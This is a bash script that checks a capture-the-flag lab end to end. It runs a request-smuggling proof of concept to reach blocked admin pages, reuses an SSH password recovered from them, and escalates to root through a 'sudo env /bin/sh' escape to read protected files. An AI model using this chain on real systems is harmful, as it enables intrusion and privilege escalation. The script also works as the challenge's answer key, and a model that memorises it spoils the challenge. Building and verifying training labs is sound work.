#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, same
# as every other box in this series. Drives the REAL exploit chain --
# a genuine CL.TE HTTP request-smuggling desync (smuggle_poc.py) that
# steals two blocked /admin/* responses through frontproxy's own
# reused backend connection, then a real SSH foothold and GTFOBins
# 'env' escape -- not a shortcut around any of it.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2224
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
OPS_SSH_PASSWORD="NimbusOps-Patch-Me-2026!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'cloudbreak-master-frontdoor:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

SSH "command -v curl >/dev/null 2>&1 || sudo apt-get install -y -qq curl >/dev/null 2>&1"
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"

echo "== Flag 1-2: frontproxy's own locally-served pages (no backend involved) =="
HOMEPAGE=$(SSH "curl -s http://localhost:80/")
F1=$(echo "$HOMEPAGE" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
DOCS=$(SSH "curl -s http://localhost:80/docs")
F2=$(echo "$DOCS" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"

echo "== Flag 3: a normal (non-admin) path really does forward to admin-api =="
PING=$(SSH "curl -s http://localhost:80/internal/ping")
F3=$(echo "$PING" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"

echo "== Confirming the edge block actually blocks a direct /admin/* request =="
DIRECT_ADMIN=$(SSH "curl -s -o /dev/null -w '%{http_code}' http://localhost:80/admin/dashboard")
[ "$DIRECT_ADMIN" = "403" ] || { echo "direct /admin/dashboard wasn't blocked (got $DIRECT_ADMIN)" >&2; exit 1; }

echo "== Flags 4-5: THE real exploit -- a CL.TE request-smuggling desync that =="
echo "== steals both blocked /admin/* responses through frontproxy's own =="
echo "== reused backend connection (see smuggle_poc.py for the mechanism) =="
SSH "cat > /tmp/smuggle_poc.py" < scripts/smuggle_poc.py
SMUGGLE_OUT=$(SSH "python3 /tmp/smuggle_poc.py")

DASHBOARD_BODY=$(echo "$SMUGGLE_OUT" | sed -n '/DASHBOARD_RESPONSE_START/,/DASHBOARD_RESPONSE_END/p')
F4=$(echo "$DASHBOARD_BODY" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

USERS_BODY=$(echo "$SMUGGLE_OUT" | sed -n '/USERS_RESPONSE_START/,/USERS_RESPONSE_END/p')
F5=$(echo "$USERS_BODY" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"
echo "$USERS_BODY" | grep -q "$OPS_SSH_PASSWORD" || { echo "smuggled /admin/users response is missing ops's ssh password" >&2; exit 1; }

echo "== Flag 6: SSH foothold on admin-api (port 2222) as ops, using the =="
echo "== credential recovered from the smuggled /admin/users response =="
F6=$(SSH "sshpass -p '$OPS_SSH_PASSWORD' ssh -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ops@localhost 'cat user.txt'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"

echo "== Flag 7: the privesc hint, readable by ops with no escalation needed =="
F7=$(SSH "sshpass -p '$OPS_SSH_PASSWORD' ssh -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ops@localhost 'cat notes.txt'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

SUDO_L=$(SSH "sshpass -p '$OPS_SSH_PASSWORD' ssh -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ops@localhost 'sudo -l'")
echo "$SUDO_L" | grep -q "/usr/bin/env" || { echo "sudo -l doesn't show the env grant" >&2; exit 1; }

echo "== Flags 8-10: the real 'env' GTFOBins escape (sudo env /bin/sh <script>), =="
echo "== as ops -- a different binary from every other GTFOBins escape already =="
echo "== used elsewhere in this project (less/tar/vi/python3/find/nmap/awk/perl) =="
# Written to a file over the OUTER ssh session's own stdin (the same
# safe pattern used for every other inline-code GTFOBins escape in
# this project) rather than inlined as a shell argument -- this
# already nests three levels of shell quoting (local -> outer
# provisioning SSH -> inner sshpass/ssh as ops on port 2222).
escalate_via_env() {
    local script_body="$1" outfile="/tmp/x_$$.sh"
    SSH "cat > $outfile" <<< "$script_body"
    SSH "sshpass -p '$OPS_SSH_PASSWORD' ssh -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ops@localhost 'sudo env /bin/sh $outfile'"
}
AUDIT_OUT=$(escalate_via_env "cat /root/secret/audit.log")
F8=$(echo "$AUDIT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

ROOT_OUT=$(escalate_via_env "cat /root/secret/checkpoint.txt /root/root.txt; id")
echo "$ROOT_OUT" | grep -q "uid=0(root)" || { echo "env GTFOBins escalation did not reach uid 0: $ROOT_OUT" >&2; exit 1; }
F9=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
check 9 "$F9"
F10=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
